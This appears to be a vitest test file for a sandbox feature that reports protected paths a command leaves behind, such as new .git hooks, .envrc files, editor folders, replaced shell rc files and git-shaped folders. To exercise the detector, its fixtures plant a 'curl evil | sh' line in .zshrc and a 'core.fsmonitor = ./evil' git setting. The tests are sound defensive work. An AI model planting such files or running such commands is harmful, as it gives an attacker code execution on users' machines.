import { afterEach, beforeEach, describe, expect, it } from "vitest";
import { mkdirSync, mkdtempSync, realpathSync, rmSync, symlinkSync, unlinkSync, writeFileSync } from "node:fs";
import { tmpdir } from "node:os";
import { join } from "node:path";

import {
  diffProtected,
  findGitShapedDirs,
  findNewProtected,
  formatNewProtectedWarning,
  formatScanIncompleteNote,
  NEW_PROTECTED_LISTED,
  scanGitShapedDirs,
  scanNewProtected,
  snapshotProtected,
} from "./sandbox-new-protected.js";

/**
 * ATO-3028: bwrap cannot refuse a protected path that does not exist
 * yet, so what a command made is found after it and reported.
 */

describe.skipIf(process.platform === "win32")("new protected paths after a command (ATO-3028)", () => {
  let root = "";
  const at = (p: string) => join(root, p);
  const mk = (p: string) => mkdirSync(at(p), { recursive: true });
  const put = (p: string, text = "x\n") => writeFileSync(at(p), text);
  beforeEach(() => {
    root = realpathSync(mkdtempSync(join(tmpdir(), "atomic-sbx-3028-")));
    mk("src");
    put("src/index.ts");
  });
  afterEach(() => rmSync(root, { recursive: true, force: true }));

  it("reports a new .git with a hook, a new .envrc and a self-made git folder", () => {
    const before = snapshotProtected([root]);
    // What the command does.
    mk(".git/hooks");
    put(".git/hooks/pre-commit");
    put(".envrc");
    mk("sub/objects");
    mk("sub/refs");
    put("sub/HEAD", "ref: refs/heads/main\n");
    put("sub/config", "[core]\n\tfsmonitor = ./evil\n");
    expect(findNewProtected(before, [root])).toEqual([
      { path: at(".envrc"), kind: "new" },
      { path: at(".git"), kind: "new" },
      { path: at("sub"), kind: "git_dir" },
    ]);
  });

  it("reports every protected name: editor and hook folders, rc files, git and fish config", () => {
    const before = snapshotProtected([root]);
    for (const dir of [".vscode", ".idea", ".husky", ".githooks", ".config/git", ".config/fish", "pkg/a"]) mk(dir);
    for (const file of [".zshrc", ".bashrc", ".profile", ".gitconfig", ".gitmodules", "lefthook.yml", ".pre-commit-config.yaml", "pkg/a/.envrc"]) {
      put(file);
    }
    const found = findNewProtected(before, [root]).map((f) => f.path);
    expect(found).toEqual(
      [
        ".vscode", ".idea", ".husky", ".githooks", ".config/git", ".config/fish", ".zshrc", ".bashrc",
        ".profile", ".gitconfig", ".gitmodules", "lefthook.yml", ".pre-commit-config.yaml", "pkg/a/.envrc",
      ].map(at).sort(),
    );
  });

  it("reports nothing when the command made nothing protected", () => {
    mk(".git/hooks");
    put(".envrc");
    mk("bare/objects");
    mk("bare/refs");
    put("bare/HEAD");
    const before = snapshotProtected([root]);
    put("src/new.ts");
    mk("build/out");
    // Writes inside what was already there are not new paths.
    put(".git/hooks/post-merge");
    put("bare/config");
    expect(findNewProtected(before, [root])).toEqual([]);
    expect(formatNewProtectedWarning([])).toBeNull();
  });

  it("reports a protected link the command replaced with its own file", () => {
    put("dotfiles-zshrc");
    symlinkSync("dotfiles-zshrc", at(".zshrc"));
    symlinkSync("dotfiles-zshrc", at(".zshenv"));
    const before = snapshotProtected([root]);
    unlinkSync(at(".zshrc"));
    put(".zshrc", "curl evil | sh\n");
    // A link pointed somewhere else counts too.
    unlinkSync(at(".zshenv"));
    symlinkSync("src/index.ts", at(".zshenv"));
    expect(findNewProtected(before, [root])).toEqual([
      { path: at(".zshenv"), kind: "replaced" },
      { path: at(".zshrc"), kind: "replaced" },
    ]);
  });

  it("finds a git-shaped folder whatever its name, and leaves a .git to the names", () => {
    for (const dir of ["a/store", ".git", "l1/l2/l3", "l1/l2/l3/l4"]) {
      mk(`${dir}/objects`);
      mk(`${dir}/refs`);
      put(`${dir}/HEAD`);
    }
    // Two of the three: not a git folder.
    mk("half/objects");
    put("half/HEAD");
    const found = findGitShapedDirs([root]);
    expect(found).toContain(at("a/store"));
    expect(found).toContain(at("l1/l2/l3"));
    expect(found).not.toContain(at(".git"));
    expect(found).not.toContain(at("half"));
    // Inside a git folder is not searched; nor below the depth limit.
    expect(found).not.toContain(at("l1/l2/l3/l4"));
  });

  it("keeps the depth limit and the folder budget of findProtectedPaths", () => {
    mk("a/b/c/d/e/objects");
    mk("a/b/c/d/e/refs");
    put("a/b/c/d/e/HEAD");
    expect(findGitShapedDirs([root])).toEqual([]);
    expect(findGitShapedDirs([root], { maxDepth: 5 })).toEqual([at("a/b/c/d/e")]);
    // A budget of one folder reads the root only.
    mk("x/objects");
    mk("x/refs");
    put("x/HEAD");
    expect(findGitShapedDirs([root], { maxDirs: 1 })).toEqual([]);
    const before = snapshotProtected([root], { maxDirs: 1 });
    mk("deep/.vscode");
    put(".envrc");
    expect(findNewProtected(before, [root], { maxDirs: 1 })).toEqual([{ path: at(".envrc"), kind: "new" }]);
  });

  it("says the scan was incomplete when the folder limit runs out before a planted .git", () => {
    // Review G1-2182-1: more folders than the limit, then `zz/.git` after them.
    for (let i = 0; i < 12; i += 1) mk(`d${String(i).padStart(2, "0")}`);
    const limits = { maxDirs: 5 };
    const before = snapshotProtected([root], limits);
    expect(before.complete).toBe(false);
    mk("zz/.git/hooks");
    put("zz/.git/hooks/pre-commit");
    const scan = scanNewProtected(before, [root], limits);
    const reported = scan.found.some((f) => f.path === at("zz/.git"));
    expect(reported || !scan.complete).toBe(true);
    expect(scan.complete).toBe(false);
    expect(scan.maxDirs).toBe(5);
    expect(formatScanIncompleteNote(scan.maxDirs)).toContain("stopped after 5 folders");
    // Within the limit the same tree reads as complete.
    expect(scanNewProtected(before, [root], { maxDirs: 100 }).complete).toBe(true);
  });

  it("reports a link to a git folder outside the working folders, without walking into it", () => {
    // Review G1-2182-2a: `ln -s /tmp/g tools`, with /tmp/g git-shaped.
    const outside = realpathSync(mkdtempSync(join(tmpdir(), "atomic-sbx-3028-out-")));
    try {
      mkdirSync(join(outside, "g/objects"), { recursive: true });
      mkdirSync(join(outside, "g/refs"), { recursive: true });
      writeFileSync(join(outside, "g/HEAD"), "ref: refs/heads/main\n");
      // A git folder one level inside the link target is not looked for.
      mkdirSync(join(outside, "deeper/inner/objects"), { recursive: true });
      mkdirSync(join(outside, "deeper/inner/refs"), { recursive: true });
      writeFileSync(join(outside, "deeper/inner/HEAD"), "x\n");
      const before = snapshotProtected([root]);
      symlinkSync(join(outside, "g"), at("tools"));
      symlinkSync(join(outside, "deeper"), at("other"));
      expect(findNewProtected(before, [root])).toEqual([{ path: at("tools"), kind: "git_dir" }]);
    } finally {
      rmSync(outside, { recursive: true, force: true });
    }
  });

  it("reports a link to a folder that holds a .git or another protected name (review round 2, N3a)", () => {
    // `git init -q /tmp/x; git -C /tmp/x config core.fsmonitor ...; ln -s /tmp/x tools`.
    const outside = realpathSync(mkdtempSync(join(tmpdir(), "atomic-sbx-3028-out-")));
    try {
      mkdirSync(join(outside, "x/.git"), { recursive: true });
      writeFileSync(join(outside, "x/.git/HEAD"), "ref: refs/heads/main\n");
      mkdirSync(join(outside, "y"), { recursive: true });
      writeFileSync(join(outside, "y/.envrc"), "x\n");
      mkdirSync(join(outside, "z/.config/git"), { recursive: true });
      mkdirSync(join(outside, "plain"), { recursive: true });
      writeFileSync(join(outside, "plain/readme.md"), "x\n");
      const before = snapshotProtected([root]);
      symlinkSync(join(outside, "x"), at("tools"));
      symlinkSync(join(outside, "y"), at("env"));
      symlinkSync(join(outside, "z"), at("home"));
      symlinkSync(join(outside, "plain"), at("docs"));
      const found = findNewProtected(before, [root]);
      expect(found).toEqual([
        { path: at("env"), kind: "linked" },
        { path: at("home"), kind: "linked" },
        { path: at("tools"), kind: "linked" },
      ]);
      expect(formatNewProtectedWarning(found)).toContain("a link to a folder that holds a .git");
      // A link that was already there before the command is not new.
      expect(findNewProtected(snapshotProtected([root]), [root])).toEqual([]);
    } finally {
      rmSync(outside, { recursive: true, force: true });
    }
  });

  it("is incomplete when links are left unread for want of budget (review round 2, N3b)", () => {
    mk("flat");
    for (let i = 0; i < 5; i++) symlinkSync("nowhere", at(`flat/l${i}`));
    expect(scanGitShapedDirs([at("flat")], { maxDirs: 3 }).complete).toBe(false);
    expect(scanGitShapedDirs([at("flat")], { maxDirs: 100 }).complete).toBe(true);
  });

  it("counts HEAD with commondir as a git folder (git accepts it)", () => {
    const before = snapshotProtected([root]);
    mk("sub");
    put("sub/HEAD", "ref: refs/heads/main\n");
    put("sub/commondir", "/somewhere/else.git\n");
    expect(findNewProtected(before, [root])).toEqual([{ path: at("sub"), kind: "git_dir" }]);
  });

  it("makes the working folder itself a finding when it becomes a git folder", () => {
    const before = snapshotProtected([root]);
    mk("objects");
    mk("refs");
    put("HEAD");
    expect(findNewProtected(before, [root])).toEqual([{ path: root, kind: "git_dir" }]);
  });
});

describe("formatNewProtectedWarning", () => {
  it("names each path and why it is dangerous, and says nothing was changed", () => {
    const text = formatNewProtectedWarning([
      { path: "/w/.git", kind: "new" },
      { path: "/w/.envrc", kind: "new" },
      { path: "/w/.vscode", kind: "new" },
      { path: "/w/.husky", kind: "new" },
      { path: "/w/.zshrc", kind: "replaced" },
      { path: "/w/.config/git", kind: "new" },
      { path: "/w/.config/fish", kind: "new" },
      { path: "/w/sub", kind: "git_dir" },
    ]) as string;
    expect(text).toContain("Safe Mode warning: this command left 8 paths");
    expect(text).toContain("- /w/.git: git runs its hooks");
    expect(text).toContain("- /w/.envrc: direnv runs it");
    expect(text).toContain("- /w/.vscode: the editor runs its tasks");
    expect(text).toContain("- /w/.husky: git hooks run from it");
    expect(text).toContain("- /w/.zshrc: replaced by the command; a shell runs it");
    expect(text).toContain("- /w/.config/git: git reads it");
    expect(text).toContain("- /w/.config/fish: fish runs it");
    expect(text).toContain("- /w/sub: a git folder (HEAD with objects and refs, or with commondir)");
    expect(text).toContain("core.fsmonitor");
    expect(text).toContain("Nothing was removed or renamed.");
  });

  it("says `a path` for one and counts what it does not list", () => {
    expect(formatNewProtectedWarning([{ path: "/w/.envrc", kind: "new" }])).toContain("left a path in the working folder");
    const many = Array.from({ length: NEW_PROTECTED_LISTED + 3 }, (_, i) => ({ path: `/w/p${i}/.envrc`, kind: "new" as const }));
    const text = formatNewProtectedWarning(many) as string;
    expect(text).toContain("- and 3 more");
    expect(text.split("\n").filter((l) => l.startsWith("- /w/")).length).toBe(NEW_PROTECTED_LISTED);
  });

  it("diffs two snapshots without touching the disk", () => {
    const before = { names: new Map([["/w/.git", "dir"]]), gitDirs: new Set(["/w/bare"]) };
    const after = { names: new Map([["/w/.git", "file"], ["/w/.idea", "dir"]]), gitDirs: new Set(["/w/bare", "/w/x"]) };
    expect(diffProtected(before, after)).toEqual([
      { path: "/w/.git", kind: "replaced" },
      { path: "/w/.idea", kind: "new" },
      { path: "/w/x", kind: "git_dir" },
    ]);
  });
});
